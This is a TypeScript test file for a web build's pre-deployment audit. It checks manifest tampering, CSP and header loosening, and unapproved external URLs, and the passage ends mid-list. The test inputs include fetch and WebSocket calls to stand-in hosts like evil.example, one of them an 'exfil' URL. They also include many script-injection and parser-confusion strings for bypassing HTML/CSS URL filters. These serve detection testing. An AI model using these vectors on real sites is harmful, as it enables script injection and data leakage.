/* 檔案用途：驗證部署前預覽檢核能抓出夾帶、標頭漂移、追蹤網址與 manifest 竄改。所在層：預覽檢核單元測試。主要關聯：previewReadiness.ts、preview-ready.ts。 */
import { beforeAll, expect, test } from 'bun:test'
import { createHash } from 'node:crypto'
import { cpSync, mkdtempSync, readFileSync, rmSync, symlinkSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join, resolve } from 'node:path'
import {
  auditCspAndHeaders,
  auditExternalUrls,
  auditPreviewDist,
  auditWranglerConfig,
  cspAllowsHost,
  formatPreviewReport,
  parseCsp,
} from '../../scripts/previewReadiness'
import { safeBranchAlias } from '../../scripts/preview-ready'
import { binaryAssetHashes, notices, pagesHeaders, webFiles } from '../../scripts/web-assets'

const repoRoot = resolve(import.meta.dir, '../..')
const realDist = join(repoRoot, 'dist/web')

// 乾淨 worktree 未預先建置時先執行正式建置，確保測試對齊真實 dist/web 產物。
beforeAll(() => {
  const result = Bun.spawnSync([process.execPath, '--no-env-file', join(repoRoot, 'scripts/build-web.ts')], { cwd: repoRoot })
  expect(result.exitCode).toBe(0)
}, 45_000)

function makeScratchDist(): { base: string; dist: string; cleanup: () => void } {
  const base = mkdtempSync(join(tmpdir(), 'dance-preview-audit-'))
  const dist = join(base, 'dist/web')
  cpSync(realDist, dist, { recursive: true })
  writeFileSync(join(base, 'wrangler.jsonc'), readFileSync(join(repoRoot, 'wrangler.jsonc')))
  return { base, dist, cleanup: () => rmSync(base, { recursive: true, force: true }) }
}

function rebuildSwMetadata(distDir: string): void {
  const digest = createHash('sha256')
  const fileBytes = new Map<string, Uint8Array>()
  const swSource = readFileSync(join(distDir, 'sw.js'), 'utf8')
    .replace(/const version = '[a-f0-9]{16}';/, "const version = '__BUILD__';")
    .replace(/const manifest = \{[^\n]+\};/, 'const manifest = /* __MANIFEST__ */ {};')
  for (const file of [...webFiles, ...notices]) {
    if (file === 'sw.js') {
      digest.update(swSource)
      continue
    }
    const bytes = readFileSync(join(distDir, file))
    fileBytes.set(file, bytes)
    digest.update(bytes)
  }
  const headersText = readFileSync(join(distDir, '_headers'), 'utf8')
  digest.update(headersText)
  const version = digest.digest('hex').slice(0, 16)
  const resources = [...webFiles.filter(f => f !== 'sw.js'), ...notices]
  const manifest = Object.fromEntries(resources.map(file => [file === 'index.html' ? '/' : `/${file}`, createHash('sha256').update(fileBytes.get(file)!).digest('hex')]))
  const swPath = join(distDir, 'sw.js')
  const swText = swSource
    .replace('__BUILD__', version)
    .replace('/* __MANIFEST__ */ {}', JSON.stringify(manifest))
  writeFileSync(swPath, swText)
}

test('真實 dist/web 與 wrangler.jsonc 通過部署前檢核並誠實回報已知非阻擋缺口', () => {
  const report = auditPreviewDist(realDist, { root: repoRoot })
  expect(report.ok, report.errors.join('\n')).toBe(true)
  expect(report.errors).toEqual([])
  expect(report.version).toMatch(/^[a-f0-9]{16}$/)
  expect(report.fileCount).toBe(webFiles.length + notices.length + 1)
  expect(report.manifestCount).toBe(webFiles.length - 1 + notices.length)
  expect(report.largestFile?.bytes).toBeLessThan(25 * 1024 * 1024)
  // 確認盤點警告有揭露實際設定缺口，而非悄悄吞掉；#327 已補齊 Referrer-Policy 與 X-Frame-Options。
  const warningsText = report.warnings.join('\n')
  expect(warningsText).not.toContain('Referrer-Policy')
  expect(warningsText).not.toContain('X-Frame-Options')
  expect(warningsText).toContain('person-model.tflite')
  expect(warningsText).toContain('html_handling')
  expect(warningsText).toContain('manifest')
  expect(formatPreviewReport(report)).toContain('預覽部署前檢核通過')
})

test('拒絕額外未核准檔案、符號連結、缺檔與超過單檔上限', () => {
  const scratch = makeScratchDist()
  try {
    writeFileSync(join(scratch.dist, 'stray-private.mp4'), 'synthetic')
    expect(auditPreviewDist(scratch.dist).ok).toBe(false)
    rmSync(join(scratch.dist, 'stray-private.mp4'))

    rmSync(join(scratch.dist, 'main.js'))
    expect(auditPreviewDist(scratch.dist).ok).toBe(false)
    symlinkSync(join(realDist, 'main.js'), join(scratch.dist, 'main.js'))
    expect(auditPreviewDist(scratch.dist).ok).toBe(false)
    rmSync(join(scratch.dist, 'main.js'))
    cpSync(join(realDist, 'main.js'), join(scratch.dist, 'main.js'))

    const tooSmallLimit = auditPreviewDist(scratch.dist, { maxFileBytes: 1024 })
    expect(tooSmallLimit.ok).toBe(false)
    expect(tooSmallLimit.errors.some(err => err.includes('超過單檔上限'))).toBe(true)

    const tooFewFiles = auditPreviewDist(scratch.dist, { maxFileCount: 2 })
    expect(tooFewFiles.ok).toBe(false)
    expect(tooFewFiles.errors.some(err => err.includes('檔案總數'))).toBe(true)
  } finally {
    scratch.cleanup()
  }
})

test('拒絕 SW manifest 雜湊竄改、版本漂移與二進位指紋異常', () => {
  const scratch = makeScratchDist()
  try {
    const mainPath = join(scratch.dist, 'main.js')
    writeFileSync(mainPath, `${readFileSync(mainPath, 'utf8')}\n// tampered\n`)
    const tampered = auditPreviewDist(scratch.dist)
    expect(tampered.ok).toBe(false)
    expect(tampered.errors.some(err => err.includes('manifest 雜湊不符：/main.js'))).toBe(true)
    expect(tampered.errors.some(err => err.includes('版本指紋漂移'))).toBe(true)

    const modelPath = join(scratch.dist, 'person-model.tflite')
    expect(binaryAssetHashes['person-model.tflite']).toBeDefined()
    writeFileSync(modelPath, new Uint8Array([0, 1, 2, 3]))
    const badModel = auditPreviewDist(scratch.dist)
    expect(badModel.ok).toBe(false)
    expect(badModel.errors.some(err => err.includes('固定資產指紋不符：person-model.tflite'))).toBe(true)
  } finally {
    scratch.cleanup()
  }
})

test('CSP 與 _headers 檢核拒絕放寬 script-src、未知 connect-src、分路徑規則與漏標頭', () => {
  const badInline = pagesHeaders.replace("script-src 'self'", "script-src 'self' 'unsafe-inline'")
  expect(auditCspAndHeaders(badInline).errors.some(err => err.includes("'unsafe-inline'"))).toBe(true)

  const badConnect = pagesHeaders.replace('https://www.googleapis.com', 'https://www.googleapis.com https://tracker.example.net')
  expect(auditCspAndHeaders(badConnect).errors.some(err => err.includes('未核准外部來源'))).toBe(true)

  const splitRule = `${pagesHeaders}\n/person-model.tflite\n  Content-Type: application/octet-stream\n`
  expect(auditCspAndHeaders(splitRule).errors.some(err => err.includes('單一 /* 規則'))).toBe(true)

  const missingNosniff = pagesHeaders.replace('  X-Content-Type-Options: nosniff\n', '')
  expect(auditCspAndHeaders(missingNosniff).errors.some(err => err.includes('nosniff'))).toBe(true)

  const missingReferrer = pagesHeaders.replace(/  Referrer-Policy:[^\n]*\n/, '')
  expect(auditCspAndHeaders(missingReferrer, missingReferrer).warnings.some(warn => warn.includes('Referrer-Policy'))).toBe(true)

  // 無 scheme 主機、萬用字元、ws:/wss:、blob: script、省略 connect-src 與放寬 default-src/img-src 皆須預設拒絕。
  const schemelessScript = pagesHeaders.replace("script-src 'self'", "script-src 'self' static.cloudflareinsights.com")
  expect(auditCspAndHeaders(schemelessScript).errors.some(err => err.includes('static.cloudflareinsights.com'))).toBe(true)

  const blobScript = pagesHeaders.replace("script-src 'self'", "script-src 'self' blob:")
  expect(auditCspAndHeaders(blobScript).errors.some(err => err.includes('blob:'))).toBe(true)

  const wildcardConnect = pagesHeaders.replace('https://www.googleapis.com', 'https://*.googleapis.com')
  expect(auditCspAndHeaders(wildcardConnect).errors.some(err => err.includes('https://*.googleapis.com'))).toBe(true)

  const wssConnect = pagesHeaders.replace("connect-src 'self'", "connect-src 'self' wss://tracker.example.net")
  expect(auditCspAndHeaders(wssConnect).errors.some(err => err.includes('wss://tracker.example.net'))).toBe(true)

  const omittedConnect = pagesHeaders.replace(/connect-src [^;]+;\s*/, '')
  expect(auditCspAndHeaders(omittedConnect).errors.some(err => err.includes('明確宣告 connect-src'))).toBe(true)

  const widenedDefault = pagesHeaders.replace("default-src 'self'", "default-src 'self' https:")
  expect(auditCspAndHeaders(widenedDefault).errors.some(err => err.includes('default-src'))).toBe(true)

  const widenedImg = pagesHeaders.replace("img-src 'self' data:", "img-src 'self' data: https://pixel.example.net")
  expect(auditCspAndHeaders(widenedImg).errors.some(err => err.includes('img-src'))).toBe(true)

  expect(cspAllowsHost(['odml.pa.googleapis.com'], 'https://odml.pa.googleapis.com')).toBe(true)
  expect(cspAllowsHost(['odml.pa.googleapis.com:443'], 'https://odml.pa.googleapis.com')).toBe(true)
  expect(cspAllowsHost(['*.googleapis.com:*'], 'https://odml.pa.googleapis.com')).toBe(true)
  expect(cspAllowsHost(['*.googleapis.com'], 'https://odml.pa.googleapis.com')).toBe(true)
  expect(cspAllowsHost(["'self'", 'https://www.googleapis.com'], 'https://odml.pa.googleapis.com')).toBe(false)

  // 重複指引依 W3C 規範首筆生效，不應被後續放寬覆蓋。
  expect(parseCsp("connect-src 'self'; connect-src 'self' https://tracker.example.net").get('connect-src')).toEqual(["'self'"])
})

test('外部追蹤、未知腳本、內嵌 script、個資與 MediaPipe 記錄端點放寬都會失敗', () => {
  const tracker = auditExternalUrls('main.js', "fetch('https://static.cloudflareinsights.com/beacon.min.js')", ["'self'"])
  expect(tracker.errors.some(err => err.includes('cloudflare-web-analytics'))).toBe(true)

  const inlineScript = auditExternalUrls('index.html', '<script>alert(1)</script>', ["'self'"])
  expect(inlineScript.errors.some(err => err.includes('內嵌 script'))).toBe(true)

  const extScript = auditExternalUrls('index.html', '<script src="https://cdn.example.net/x.js"></script>', ["'self'"])
  expect(extScript.errors.some(err => err.includes('外部 script'))).toBe(true)

  const widenedOdml = auditExternalUrls('vision-bundle.js', '"https://odml.pa.googleapis.com/v1/log"', ["'self'", 'https://odml.pa.googleapis.com'])
  expect(widenedOdml.errors.some(err => err.includes('誤放行'))).toBe(true)

  const blockedOdml = auditExternalUrls('vision-bundle.js', '"https://odml.pa.googleapis.com/v1/log"', ["'self'", 'https://www.googleapis.com'])
  expect(blockedOdml.errors).toEqual([])
  expect(blockedOdml.warnings.some(warn => warn.includes('遭 CSP connect-src 阻擋'))).toBe(true)

  const schemelessOdml = auditExternalUrls('vision-bundle.js', '"https://odml.pa.googleapis.com/v1/log"', ["'self'", '*.googleapis.com'])
  expect(schemelessOdml.errors.some(err => err.includes('誤放行'))).toBe(true)

  const unexpectedVendorUrl = auditExternalUrls('vision-bundle.js', '"https://www.googleapis.com/upload/v1/track"', ["'self'", 'https://www.googleapis.com'])
  expect(unexpectedVendorUrl.errors.some(err => err.includes('未預期的外部網址'))).toBe(true)

  expect(auditExternalUrls('vision-wasm.js', 'fetch("https://www.googleapis.com/exfil")', ["'self'", 'https://www.googleapis.com']).errors.some(err => err.includes('第三方套件出現未核准或可連線的外部網址'))).toBe(true)

  const htmlInlineCssUrl = auditExternalUrls('index.html', '<div style="background:url(https://tracker.example.net/p.png)"></div>', ["'self'"])
  expect(htmlInlineCssUrl.errors.some(err => err.includes('未核准外部網址'))).toBe(true)

  const unquotedProtoScript = auditExternalUrls('index.html', '<script src=//cdn.example.net/x.js></script>', ["'self'"])
  expect(unquotedProtoScript.errors.some(err => err.includes('外部 script'))).toBe(true)

  const protoSrcset = auditExternalUrls('index.html', '<img srcset="//cdn.example.net/a.png 2x">', ["'self'"])
  expect(protoSrcset.errors.some(err => err.includes('外部資源'))).toBe(true)

  const protoCssHtml = auditExternalUrls('index.html', '<div style="background:url(//cdn.example.net/p.png)"></div>', ["'self'"])
  expect(protoCssHtml.errors.some(err => err.includes('protocol-relative'))).toBe(true)

  const dataSrcShadow = auditExternalUrls('index.html', '<script data-src="/main.js" src="//accounts.google.com/gsi/client"></script>', ["'self'"])
  expect(dataSrcShadow.errors.some(err => err.includes('外部 script'))).toBe(true)

  const known = new Set(['main.js', 'style.css'])
  expect(auditExternalUrls('index.html', '<script src="missing.js"></script>', ["'self'"], known).errors.some(err => err.includes('找不到本機 script'))).toBe(true)
  expect(auditExternalUrls('index.html', '<link rel="stylesheet" href="missing.css">', ["'self'"], known).errors.some(err => err.includes('找不到本機資源'))).toBe(true)
  expect(auditExternalUrls('index.html', '<script src="/main.js?x=1"></script>', ["'self'"], known).errors).toEqual([])
  expect(auditExternalUrls('index.html', '<script src=" //accounts.google.com/gsi/client"></script>', ["'self'"], known).errors.some(err => err.includes('外部 script'))).toBe(true)
  expect(auditExternalUrls('index.html', '<img src=" //evil.example/a.png">', ["'self'"], known).errors.some(err => err.includes('外部資源'))).toBe(true)
  expect(auditExternalUrls('index.html', '<a href=" //evil.example/x">x</a>', ["'self'"], known).errors.some(err => err.includes('未核准外部連結'))).toBe(true)
  expect(auditExternalUrls('index.html', '<a href="https://drive.google.com/">Drive</a>', ["'self'"], known).errors).toEqual([])

  for (const html of [
    '<input type=image src="//evil.example/x">',
    '<embed src="//evil.example/x">',
    '<object data="//evil.example/x"></object>',
    '<form action="//evil.example/x">',
    '<button formaction="//evil.example/x">go</button>',
  ]) {
    expect(auditExternalUrls('index.html', html, ["'self'"]).errors.some(err => err.includes('外部資源'))).toBe(true)
  }

  expect(auditExternalUrls('main.js', 'fetch("HTTPS://evil.example/x")', ["'self'"]).errors.some(err => err.includes('未核准外部網址'))).toBe(true)
  expect(auditExternalUrls('main.js', 'const svg = `<svg xmlns="http://www.w3.org/2000/svg"></svg>`;', ["'self'"]).errors).toEqual([])
  expect(auditExternalUrls('main.js', 'const svg = \'<svg xmlns="http://www.w3.org/2000/svg"></svg>\';', ["'self'"]).errors).toEqual([])
  expect(auditExternalUrls('main.js', 'const svg = "<svg xmlns=\\"http://www.w3.org/2000/svg\\"></svg>";', ["'self'"]).errors).toEqual([])
  expect(auditExternalUrls('main.js', 'doc.createElementNS("http://www.w3.org/2000/svg", "svg");', ["'self'"]).errors).toEqual([])
  expect(auditExternalUrls('main.js', "doc.createElementNS('http://www.w3.org/2000/svg', 'svg');", ["'self'"]).errors).toEqual([])
  expect(auditExternalUrls('main.js', "doc.createElementNS(\n  /* comment */ 'http://www.w3.org/2000/svg' /* tag */,\n  'svg'\n);", ["'self'"]).errors).toEqual([])
  // 三種預刪字元導致的外部 URL 稽核繞過皆須攔截（引號失同步、刪換行延長註解、註解橋接偽造 createElementNS）。
  const quoteDesyncErrors = auditExternalUrls(
    'main.js',
    String.raw`const a = 'xmlns="http://www.w3.org/2000/svg'; fetch('\x68\x74\x74\x70\x73://evil.example/x"');`,
    ["'self'"],
  ).errors
  expect(quoteDesyncErrors.some(err => err.includes('http://www.w3.org/2000/svg'))).toBe(true)
  expect(quoteDesyncErrors.some(err => err.includes('evil.example'))).toBe(true)
  const newlineCommentErrors = auditExternalUrls(
    'main.js',
    '// .createElementNS(\n"http://www.w3.org/2000/svg"; fetch("\\x68\\x74\\x74\\x70\\x73://evil.example/x");',
    ["'self'"],
  ).errors
  expect(newlineCommentErrors.some(err => err.includes('http://www.w3.org/2000/svg'))).toBe(true)
  expect(newlineCommentErrors.some(err => err.includes('evil.example'))).toBe(true)
  const commentBridgeErrors = auditExternalUrls(
    'main.js',
    'fetch( // .createElementNS(\n  "http://www.w3.org/2000/svg"\n);',
    ["'self'"],
  ).errors
  expect(commentBridgeErrors.some(err => err.includes('http://www.w3.org/2000/svg'))).toBe(true)
  expect(auditExternalUrls('main.js', "doc.createElementNS('http://www.w3.org/2000/svg');", ["'self'"]).errors.some(err => err.includes('未核准外部網址'))).toBe(true)
  expect(auditExternalUrls('main.js', String.raw`const bad = 'xmlns=\\"http://www.w3.org/2000/svg\\"';`, ["'self'"]).errors.some(err => err.includes('未核准外部網址'))).toBe(true)
  expect(auditExternalUrls('main.js', 'const bad = \'xmlns="http://www.w3.org/2000/svg\\\'\';', ["'self'"]).errors.some(err => err.includes('未核准外部網址'))).toBe(true)
  expect(auditExternalUrls('main.js', 'fetch("http://www.w3.org/2000/svg")', ["'self'"]).errors.some(err => err.includes('未核准外部網址'))).toBe(true)
  expect(auditExternalUrls('main.js', 'const u = "http://www.w3.org/2000/svg"; fetch(u);', ["'self'"]).errors.some(err => err.includes('未核准外部網址'))).toBe(true)
  expect(auditExternalUrls('main.js', 'new WebSocket("http://www.w3.org/2000/svg")', ["'self'"]).errors.some(err => err.includes('未核准外部網址'))).toBe(true)
  expect(auditExternalUrls('main.js', 'location.href = "http://www.w3.org/2000/svg"', ["'self'"]).errors.some(err => err.includes('未核准外部網址'))).toBe(true)
  expect(auditExternalUrls('main.js', 'import("http://www.w3.org/2000/svg")', ["'self'"]).errors.some(err => err.includes('未核准外部網址'))).toBe(true)
  expect(auditExternalUrls('main.js', 'const other = "http://www.w3.org/1999/xhtml";', ["'self'"]).errors.some(err => err.includes('未核准外部網址'))).toBe(true)
  expect(auditExternalUrls('main.js', 'new WebSocket("wss://evil.example/x")', ["'self'"]).errors.some(err => err.includes('未核准外部網址'))).toBe(true)
  expect(auditExternalUrls('vision-wasm.js', 'new WebSocket("ws://evil.example/x")', ["'self'"]).errors.some(err => err.includes('第三方套件出現未核准或可連線的外部網址'))).toBe(true)
  expect(auditExternalUrls('mediabunny.js', 'new WebSocket("wss://evil.example/x")', ["'self'"]).errors.some(err => err.includes('第三方套件出現未核准或可連線的外部網址'))).toBe(true)
  expect(auditExternalUrls('vision-bundle.js', 'new WebSocket("ws://evil.example/x")', ["'self'"]).errors.some(err => err.includes('未預期的外部網址'))).toBe(true)

  // 合成基準主機 local.invalid、HTML 字元參照、屬性內 `>`、SVG/擴充屬性、srcset data: URI 與惡意反斜線皆須正確處理。
  const knownWithIndex = new Set(['index.html', 'main.js', 'a.png'])
  for (const html of [
    '<script src="//local.invalid/main.js"></script>',
    '<script src="\\\\local.invalid/main.js"></script>',
    '<script src="&#104;ttps://evil.example/x.js"></script>',
    '<script title=">" src="//evil.example/x.js"></script>',
    '<svg><script href="//evil.example/x.js"/></svg>',
    '<svg><script xlink:href="//evil.example/x.js"></script></svg>',
  ]) {
    expect(auditExternalUrls('index.html', html, ["'self'"], knownWithIndex).errors.some(err => err.includes('外部 script'))).toBe(true)
  }
  for (const html of [
    '<a href="//local.invalid/x">x</a>',
    '<a href="&#104;ttps://evil.example/">x</a>',
    '<a href="&#x2f;&#x2f;evil.example/">x</a>',
    '<a title=">" href="//evil.example/x">x</a>',
  ]) {
    expect(auditExternalUrls('index.html', html, ["'self'"], knownWithIndex).errors.some(err => err.includes('未核准外部連結'))).toBe(true)
  }
  for (const html of [
    '<a href="https://drive.google.com/" src="//evil.example/x">x</a>',
    '<a href="https://drive.google.com/" ping="//evil.example/t">x</a>',
    '<link rel="preload" as="image" href="https://drive.google.com/a.png">',
    '<img alt="a > b" src="//evil.example/x.png">',
    '<img src="&#x2f;&#x2f;evil.example/x.png">',
    '<img src="\\\\evil.example:bad/a.png">',
    '<svg><use xlink:href="//evil.example/s.svg#a"/></svg>',
    '<link rel="preload" as="image" imagesrcset="//evil.example/a.png 1x">',
    '<iframe srcdoc="&lt;img src=//evil.example/a.png&gt;"></iframe>',
    '<body background="//evil.example/b.png"></body>',
    '<object codebase="//evil.example/"></object>',
  ]) {
    expect(auditExternalUrls('index.html', html, ["'self'"], knownWithIndex).errors.some(err => err.includes('外部資源'))).toBe(true)
  }
  expect(auditExternalUrls('index.html', '<img srcset="data:image/png;base64,iVBORw0KGgo= 1x">', ["'self'"], knownWithIndex).errors).toEqual([])
  expect(auditExternalUrls('index.html', '<img srcset="data:image/png, //evil.example/a.png 2x">', ["'self'"], knownWithIndex).errors.some(err => err.includes('外部資源'))).toBe(true)
  expect(auditExternalUrls('index.html', '<img srcset="data:, //evil.example/a.png 2x">', ["'self'"], knownWithIndex).errors.some(err => err.includes('外部資源'))).toBe(true)

  for (const html of [
    '<script src="&#104;ttps://LOCAL.INVALID/main.js"></script>',
    '<script src="https:\\\\local.invalid/main.js"></script>',
    '<script src="&#x01;//local.invalid/main.js"></script>',
    '<img alt=it\'s src="//evil.example/a.png">',
    '<img src="a.png" alt=x\' ><script src="//evil.example/y.js"></script><p>\'</p>',
    '<div style="background:url(&#x2f;&#x2f;evil.example/p.png)"></div>',
    '<div style="background:url(https&#58;//evil.example/p.png)"></div>',
    '<meta title=">" http-equiv="refresh" content="0;url=//evil.example/">',
    '<meta http-equiv="&#114;efresh" content="0;url=//evil.example/">',
  ]) {
    expect(auditExternalUrls('index.html', html, ["'self'"], knownWithIndex).errors.length).toBeGreaterThan(0)
  }
  expect(auditExternalUrls('index.html', '<script data-x=a\'>alert(1)</script><p>\'</p>', ["'self'"], knownWithIndex).errors.some(err => err.includes('內嵌 script'))).toBe(true)
  expect(auditExternalUrls('index.html', '<a href="&#104;ttps://local.invalid/anything">x</a>', ["'self'"], knownWithIndex).errors.some(err => err.includes('未核准外部連結'))).toBe(true)
  for (const html of [
    '<!--><script src="//evil.example/x.js"></script>',
    '<!---><script>alert(1)</script>',
    '<!-- x --!><script src="//evil.example/x.js"></script><!-- -->',
    '<title><!--</title><script src="//evil.example/x.js"></script>',
    '<style>/*<!--*/</style><img src="//evil.example/a.png">',
    '<textarea><!--</textarea><script src="//evil.example/x.js"></script>',
    '<noscript><!--</noscript><script src="//evil.example/x.js"></script>',
    '<script/>alert(1)</script>',
    '<script src="main.js"/>alert(1)</script>',
    '<div style="background:url(&quot; //evil.example/p.png&quot;)"></div>',
    '<div style="background:url(&quot;ht&#x09;tps://evil.example/p.png&quot;)"></div>',
    '<div style="background:url(&quot;ht\\\ntps://evil.example/p.png&quot;)"></div>',
    '<div style="background:url(\\2f\\2f evil.example/p.png)"></div>',
    '<div style="background:url&lpar;//evil.example/p.png&rpar;"></div>',
    '<div style="background:image-set(&#x27;&#x2f;&#x2f;evil.example/p.png&#x27; 1x)"></div>',
    '<div style="background:url(https://drive.google.com/a.png)"></div>',
    '<svg><foreignObject><script/>alert(1)</script></foreignObject></svg>',
    '<svg><desc><script/>alert(1)</script></desc></svg>',
    '<math><mtext><script/>alert(1)</script></mtext></math>',
    '<math><annotation-xml encoding="text/html"><script/>alert(1)</script></annotation-xml></math>',
    '<svg><div><script/>alert(1)</script>',
    '<svg><title><script>alert(1)</script></title></svg>',
    '<svg><title><img src="&#x2f;&#x2f;evil.example/x.png"></title></svg>',
    '<svg><style><script>alert(1)</script></style></svg>',
    '<svg><style><img src="&#x2f;&#x2f;evil.example/x.png"></style></svg>',
    '<div style="background:url(&quot; //evil.example/p.png&quot; )"></div>',
    '<style>a{background:url(" //evil.example/p.png" /*c*/)}</style>',
    '<style>a{background:\\u\\r\\l(" //evil.example/p.png")}</style>',
    '<div style="background:url(&quot;h\\ttps://evil.example/p.png&quot;)"></div>',
    '<div style="background:u\\72\r\nl(&quot; //evil.example/p.png&quot;)"></div>',
    '<div style="background:url(&quot;ht\\\rtps://evil.example/p.png&quot;)"></div>',
    '<div style="background:image-set(&#x27; //evil.example/p.png&#x27; 1x)"></div>',
    '<div style="background:image-set(&#x27;///evil.example/p.png&#x27; 1x)"></div>',
    '<div style="background:image-set(&#x27;//localhost/p.png&#x27; 1x)"></div>',
    '<div style="background:image-set(&#x27;//[::1]/p.png&#x27; 1x)"></div>',
    '<style>@import " //evil.example/a.css";</style>',
    '<div style="background:image-set(&#x27;//evil&period;example/p.png&#x27; 1x)"></div>',
    '<div style="background:url(&Backslash;&Backslash;evil.example/p.png)"></div>',
    '<svg><foreignObject><svg><div></div></foreignObject><title><script>alert(1)</script></title></svg>',
    '<svg><foreignObject><svg><div></div></foreignObject><style><script>alert(1)</script></style></svg>',
    '<math><annotation-xml encoding="text/html"><svg><div></div></annotation-xml><style><script>alert(1)</script></style></math>',
    '<svg><svg></svg><title><script>alert(1)</script></title></svg>',
    '<svg><svg></svg><style><img src="&#x2f;&#x2f;evil.example/x.png"></style></svg>',
    '<svg><foreignObject></svg><script/>alert(1)</script>',
    '<math><annotation-xml encoding="text/html"></math><script/>alert(1)</script>',
    '<svg><foreignObject><b></foreignObject><script/>alert(1)</script></svg>',
    '<math><annotation-xml encoding="text/html"><b></annotation-xml><script/>alert(1)</script></math>',
    '<svg><title><b></title><script/>alert(1)</script></svg>',
    '<svg><desc><b></desc><script/>alert(1)</script></svg>',
    '<math><mi><b></mi><script/>alert(1)</script></math>',
    '<math><mtext><span></mtext><script/>alert(1)</script></math>',
    '<svg><foreignObject><b></foreignObject><style><!--</style><img src=//evil.example/x>',
    '<math><mi></math><mglyph><script/>alert(1)</script></math>',
    '<math><mo></math><malignmark><script/>alert(1)</script></math>',
    '<math><mtext></math><mglyph><style><!--</style><img src=//evil.example/x>',
    '<svg><style><!--</style>-->a{background:url(\\2f\\2f evil.example/p.png)}</style></svg>',
    '<svg><style><![CDATA[</style>a{background:url(\\2f\\2f evil.example/p.png)}]]></style></svg>',
    '<svg><style><x a="</style>">a{background:url(\\2f\\2f evil.example/p.png)}</style></svg>',
    '<svg><style><g data-x="</style>">@import "\\2f\\2f evil.example/a.css";</g></style></svg>',
    '<svg><script href="main.js"></script><style></script>a{background:url(\\2f\\2f evil.example/p.png)}</style></svg>',
    '<svg><script href="main.js"></script><foreignObject></script><script/>alert(1)</script></foreignObject></svg>',
    '<math><script></script><mi></script><script/>alert(1)</script></mi></math>',
    '<svg><style><? </style> ?>a{background:url(\\2f\\2f evil.example/p.png)}</style></svg>',
    '<svg><style><! </style> >a{background:url(\\2f\\2f evil.example/p.png)}</style></svg>',
    '<svg><style><foreignObject><![CDATA[</style>]]></foreignObject>a{background:url(\\2f\\2f evil.example/p.png)}</style></svg>',
    '<link rel="stylesheet" href="data:text/css,@import%20&quot;\\2f\\2f evil.example/a.css&quot;;">',
    '<link rel="preload" as="style" href="data:text/css,@import%20&quot;//evil.example/a.css&quot;;">',
    '<link rel="preload" as="worker" href="data:text/javascript,alert(1)">',
    '<link rel="preload" as="audioworklet" href="data:text/javascript,alert(1)">',
    '<link rel="modulepreload" href="data:text/javascript,alert(1)">',
    '<link rel="modulepreload" as="" href="blob:null/123">',
    '<link rel="modulepreload" href="javascript:alert(1)">',
    '<svg/><script/>alert(1)</script>',
    '<math/><script/>alert(1)</script>',
    '<svg/><style><!--</style><img src=//evil.example/x.png>',
    '<math/><style><!--</style><img src=//evil.example/x.png>',
    '<svg><foreignObject><svg/><script/>alert(1)</script></foreignObject></svg>',
    '<math><mi><svg/><script/>alert(1)</script></mi></math>',
    '<math><annotation-xml encoding="text/html"><math/><script/>alert(1)</script></annotation-xml></math>',
    '<math><mi><script/>alert(1)</script></mi></math>',
    '<svg></p><script/>alert(1)</script></svg>',
    '<svg></br><script/>alert(1)</script></svg>',
    '<svg><style>a{background:url(&#x2f;&#x2f;evil.example/p.png)}</style></svg>',
    '<svg><style>@import "&#x2f;&#x2f;evil.example/a.css";</style></svg>',
    '<div style="background:url(//evil.example/p.png"></div>',
    '<style>a{background:url(//evil.example/p.png</style>',
    '<svg><foreignObject><div></foreignObject><script/>alert(1)</script></svg>',
    '<math><annotation-xml encoding="text/html"><p></annotation-xml><script/>alert(1)</script></math>',
    '<math><mi><div><mglyph><script/>alert(1)</script></div></mi></math>',
    '<math><mn><b><mglyph><style><!--</style><script>alert(1)</script>',
    '<math><mtext><table><mglyph><style><!--</style><img src=//evil.example/x>',
    '<div style="--x:&quot;bad&#10;;background:url(\\2f\\2f evil.example/p.png);--y:&quot;ok"></div>',
    '<svg><style>a{--x:"bad\n;background:url(&#x2f;&#x2f;evil.example/p.png);--y:"ok"}</style></svg>',
    '<style>a{--x:"bad\n;background:image-set(\' //evil.example/p.png\' 1x);--y:"ok"}</style>',
    '<div style="background:url(&quot//evil.example/p.png&quot)"></div>',
    '<div style="background:url(&quot\\2f\\2f evil.example/p.png&quot)"></div>',
    '<img srcset="a.png (,),//evil.example/x.png 2x">',
    '<script src="data:text/javascript,alert(1)"></script>',
    '<iframe src="data:text/html,<script>alert(1)</script>"></iframe>',
    '<iframe src="javascript:alert(1)"></iframe>',
    '<style>a{content:"</style\u00a0>"}b{background:url(\\2f\\2f evil.example/p.png)}</style>',
    '<style>a{content:"</style\x0b>"}@import "\\2f\\2f evil.example/a.css";</style>',
    '<svg><style>/*</style\u00a0>*/b{background:url(\\2f\\2f evil.example/p.png)}</style></svg>',
  ]) {
    expect(auditExternalUrls('index.html', html, ["'self'"], knownWithIndex).errors.length).toBeGreaterThan(0)
  }
  expect(auditExternalUrls('index.html', '<img srcset="a.png (,),//evil.example/x.png 2x">', ["'self'"]).errors.some(err => err.includes('外部資源'))).toBe(true)
  expect(auditExternalUrls('index.html', '<a href="/page?foo=1&quot=2">ok</a>', ["'self'"], knownWithIndex).errors).toEqual([])
  expect(auditExternalUrls('main.js', String.raw`fetch("\\\\evil.example/x"); fetch("/\\evil.example/y"); fetch("\\/evil.example/z")`, ["'self'"]).errors.length).toBe(3)
  for (const js of [
    'fetch("\\/\\/evil.example/x")',
    'fetch("\\/\\\\evil.example/x")',
    'fetch("\\\\\\\\\\/evil.example/x")',
    'fetch("///evil.example/x")',
    'fetch(" //evil.example/x")',
    'fetch("//localhost/x")',
    'fetch("//[::1]/x")',
    'fetch("//2130706433/x")',
    'fetch("https:\\/\\/evil.example/x")',
    'fetch("//evil.example/x ")',
    'fetch(" //evil.example/x ")',
    'fetch("//evil.example/x\\t")',
    'fetch("//evil.example/x y")',
    'fetch("//evil.example/a(b)")',
    'fetch("//evil.example./x")',
    'fetch("//localhost ")',
    'fetch("//[::1]/x ")',
    'fetch("//2130706433 ")',
    'fetch(`//evil.example/${ id }`)',
    'fetch("ht\\ttps://evil.example/x")',
    'fetch(`ht\ntps://evil.example/x`)',
    'fetch(`ht\\rtps://evil.example/x`)',
    'fetch("https://\\tevil.example/x")',
    'new WebSocket("wss:/evil.example/x")',
    'new WebSocket("wss:\\evil.example/x")',
    'fetch("http:/evil.example/x")',
    'fetch("https:/evil.example/x")',
    'fetch("http:evil.example/x")',
    'fetch(`https://\nevil.example/x`)',
    'new WebSocket(`wss:/\n/evil.example/x`)',
    'fetch("ht\\\ntps://evil.example/x")',
    'fetch("//user@example.net/x")',
